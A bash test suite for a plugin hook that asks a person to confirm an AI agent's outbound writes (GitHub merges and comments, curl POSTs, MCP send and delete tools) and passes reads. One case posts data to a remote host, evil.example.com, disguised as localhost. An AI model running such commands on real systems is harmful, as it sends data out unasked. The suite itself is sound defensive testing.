#!/usr/bin/env bash
# Tests for hooks/confirm-outbound.sh: writes to outside systems ask, reads pass, and a broken hook
# asks rather than passing. Nothing is sent: the hook only reads the command text.
# Exit 0 when every case passes.
set -euo pipefail

root=$(git rev-parse --show-toplevel)
hook="$root/plugins/maltar/hooks/confirm-outbound.sh"
t=$(mktemp -d "${TMPDIR:-/tmp}/maltar-test.XXXXXX")
trap 'rm -rf "$t"' EXIT
fails=0 count=0
unset CLAUDE_PLUGIN_ROOT CLAUDE_PLUGIN_OPTION_CONFIRM_OUTBOUND CLAUDE_PLUGIN_OPTION_OUTBOUND_SKIP CLAUDE_PLUGIN_OPTION_OUTBOUND_ALWAYS_ASK

verdict() { # payload -> ask, pass, or the raw output
  local out
  out=$(printf '%s' "$1" | bash "${HOOK:-$hook}") || { echo "exit $?"; return; }
  if [[ -z $out ]]; then echo pass
  elif [[ $(jq -r '.hookSpecificOutput.permissionDecision' <<<"$out" 2>/dev/null) == ask ]]; then echo ask
  else echo "bad output: $out"; fi
}
# Why MSYS_NO_PATHCONV: Git Bash rewrites an argument such as "/usr/bin/curl ..." into a C:/ path.
bash_call() { MSYS_NO_PATHCONV=1 jq -nc --arg c "$1" '{tool_name:"Bash",tool_input:{command:$c}}'; }
mcp_call() { jq -nc --arg n "$1" '{tool_name:$n,tool_input:{to:"a \"b\"\nc"}}'; }
expect() { # wanted label payload
  local got
  count=$((count + 1))
  got=$(verdict "$3")
  if [[ $got == "$1" ]]; then echo "ok    $1  ${2//$'\n'/ }"; else echo "FAIL  wanted $1, got $got: $2"; fails=$((fails + 1)); fi
}

# Bash writes
while IFS= read -r c; do expect ask "$c" "$(bash_call "$c")"; done <<'CASES'
gh api -X POST repos/o/r/issues -f title=x
gh api repos/o/r/issues -f title=x
gh api -XDELETE repos/o/r/issues/1/labels/x
gh api --method=PATCH repos/o/r
gh api repos/o/r/issues --input body.json
gh api graphql -f query='mutation { addComment(input: {}) { id } }'
gh api graphql -F query=@q.graphql
gh pr comment 12 --body "looks good"
gh pr merge 12 --squash
gh -R o/r pr merge 12
gh issue create --title x --body y
gh issue comment 3 -b x
gh issue close 3
cd app && gh issue close 3
git status; gh pr merge 3
curl -X POST https://api.example.com/v1/x
curl "https://api.example.com/?a=1&b=2" -X POST
curl -sXPOST https://api.example.com
curl -d 'a=1' https://api.example.com
curl --json '{"a":1}' https://api.example.com
curl --data=x https://api.example.com
curl --request DELETE https://api.example.com/1
curl -F file=@x https://api.example.com
curl -d a=1 "$URL"
curl -d a=1 http://localhost:3000 https://api.example.com
wget --post-data=a=1 https://api.example.com
wget --method=PUT https://api.example.com
/usr/bin/curl -d a https://api.example.com
sudo -u me curl -d a https://api.example.com
FOO=1 curl -d a https://api.example.com
bash -c "curl -d a https://api.example.com"
bash -lc 'cd x && gh pr merge 1'
eval "gh pr merge 1"
echo "$(curl -d a https://api.example.com)"
x=`gh issue close 3`
if true; then gh issue close 3; fi
cat f | xargs -n1 gh issue close
echo it\'s && gh issue close 3
CASES
# Built from parts, because the scrub reads user@host as an email address.
at=@
expect ask "a remote host dressed up as localhost" "$(bash_call "curl -d a=1 http://localhost${at}evil.example.com/")"
expect ask "write after a heredoc with an apostrophe" "$(bash_call $'cat > f <<\'EOF\'\ndon\'t\nEOF\ngh issue close 3')"
expect ask "write whose body is a heredoc" "$(bash_call $'gh pr comment 1 --body "$(cat <<\'EOF\'\ndon\'t; stop (now)\nEOF\n)"')"
expect ask "continued line" "$(bash_call $'curl \\\n  -X POST \\\n  https://api.example.com')"
expect ask "write after a comment with an apostrophe" "$(bash_call $'# don\'t\ngh issue close 3')"

# Bash reads and local work
while IFS= read -r c; do expect pass "$c" "$(bash_call "$c")"; done <<'CASES'
ls -la
gh api repos/o/r/issues
gh api -X GET search/code -f q=foo
gh api graphql -f query='query { viewer { login } }'
gh pr view 12 --json body
gh pr create --draft --title x --body y
gh pr edit 12 --add-reviewer x
gh issue edit 3 --add-label maltar:in-progress
gh issue list --search "comment close"
curl https://api.example.com
curl -s -o out.json https://api.example.com
curl -G -d q=1 https://api.example.com
curl -I https://api.example.com
curl -X POST http://localhost:3000/api -d '{"a":1}'
curl -d a=1 127.0.0.1:8080/x
curl -H "X-Post: delete" https://api.example.com
wget https://example.com/file.tgz
git commit -m "docs: explain gh pr merge and curl -X POST"
echo 'gh issue close 3'
grep -rn "curl -d" docs
git push -u origin feat/x
CASES
expect pass "write named only inside a heredoc body" "$(bash_call $'cat > notes.md <<EOF\ngh issue close 3\nEOF')"

# MCP tools
for n in mcp__gmail__send_message mcp__slack__slack_send_message mcp__wiki__wiki-create-pages \
  mcp__linear__createIssue mcp__stripe__create_refund mcp__github__add_issue_comment \
  mcp__plugin_x_y__delete_record mcp__docs__find_and_replace mcp__gmail__reply mcp__db__execute_sql; do
  expect ask "$n" "$(mcp_call "$n")"
done
for n in mcp__gmail__search_threads mcp__github__get_comment mcp__slack__slack_list_user_channels \
  mcp__wiki__wiki-fetch mcp__stripe__listCustomers mcp__send__get_status mcp__playwright__browser_close; do
  expect pass "$n" "$(mcp_call "$n")"
done
expect pass "other tools" '{"tool_name":"Write","tool_input":{"file_path":"x"}}'

# Settings
export CLAUDE_PLUGIN_OPTION_OUTBOUND_SKIP="mcp__memory__* mcp__gmail__create_draft"
expect pass "skip list, by server" "$(mcp_call mcp__memory__create_entities)"
expect pass "skip list, by tool" "$(mcp_call mcp__gmail__create_draft)"
expect ask "a tool the skip list does not name" "$(mcp_call mcp__gmail__send_message)"
export CLAUDE_PLUGIN_OPTION_OUTBOUND_ALWAYS_ASK="mcp__bank__* mcp__memory__create_entities"
expect ask "always-ask list" "$(mcp_call mcp__bank__get_balance)"
expect ask "always-ask wins over skip" "$(mcp_call mcp__memory__create_entities)"
unset CLAUDE_PLUGIN_OPTION_OUTBOUND_SKIP CLAUDE_PLUGIN_OPTION_OUTBOUND_ALWAYS_ASK
CLAUDE_PLUGIN_OPTION_CONFIRM_OUTBOUND=false expect pass "turned off" "$(bash_call "gh pr merge 1")"

# A broken hook asks
mkdir -p "$t/a" "$t/b/lib"
cp "$hook" "$t/a/"
HOOK="$t/a/confirm-outbound.sh" expect ask "missing lib folder" "$(bash_call ls)"
cp "$hook" "$t/b/"; cp "$root/plugins/maltar/hooks/lib/platform.sh" "$t/b/lib/"
HOOK="$t/b/confirm-outbound.sh" expect ask "missing command parser" "$(bash_call "gh pr view 1")"
expect ask "malformed input" 'not json'

# The prompt never shows a secret from a URL
out=$(printf '%s' "$(bash_call "curl -d a 'https://user:hunter2${at}api.example.com/x?token=hunter2'")" | bash "$hook")
count=$((count + 1))
if grep -q hunter2 <<<"$out" || ! grep -q 'api.example.com/x' <<<"$out"; then echo "FAIL  secret in the prompt: $out"; fails=$((fails + 1)); else echo "ok    ask  the URL is shown without its secrets"; fi

echo "$((count - fails)) of $count passed"
((fails == 0))
